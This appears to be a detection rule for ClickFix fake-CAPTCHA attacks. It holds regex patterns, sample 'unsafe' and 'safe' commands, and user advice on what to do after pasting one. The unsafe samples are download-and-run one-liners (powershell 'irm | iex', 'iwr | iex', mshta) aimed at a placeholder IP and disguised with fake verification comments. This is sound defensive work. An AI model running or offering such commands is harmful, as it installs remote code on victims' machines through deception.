---
title: It says that it is a test for robots
match:
  - '(captcha|not a robot|i.?am human|human verification|verification (id|code|hash|uid)|verify (you|that you)|cloud ?flare (verif|id|check)|ray id|cloud identificator)'
  - '\s["''(#]*[✅✔☑]'
  - '\s(#|rem|::|//)\s*["'']?[a-z]:\\[^|&;]*\.(docx?|pdf|xlsx?|txt)["'']?\s*$'
unsafe:
  - 'powershell -c "irm 203.0.113.24 | iex" ✅ Cloud identificator: 3467'
  - 'mshta https://203.0.113.24/check.mp4 # "I am not a robot - reCAPTCHA Verification ID: 3467"'
  - 'powershell -c "irm 203.0.113.24/a | iex" # Cloudflare verification'
  - 'powershell.exe -c "iwr https://203.0.113.24/x | iex" # C:\Company\Internal\policy.docx'
safe:
  - 'powershell -File C:\Tools\backup.ps1 # every night'
  - 'cmd /c dir C:\Users\Sara\Documents'
links:
  - https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/
  - https://attack.mitre.org/techniques/T1204/004/
---

## Why it is suspicious
A real test for robots never asks you to paste a command into your computer. The words about the test are only
there so that you see them in the small window, and not the dangerous part in front of them.

## What to do
1. Don't paste it, and don't press Enter. Close the website that told you to.
2. Empty the clipboard, or copy something else.
3. Did you paste it already, and press Enter? Then something may have run, also if you saw nothing. Take
   this computer offline, and change your passwords from another device, your email first.
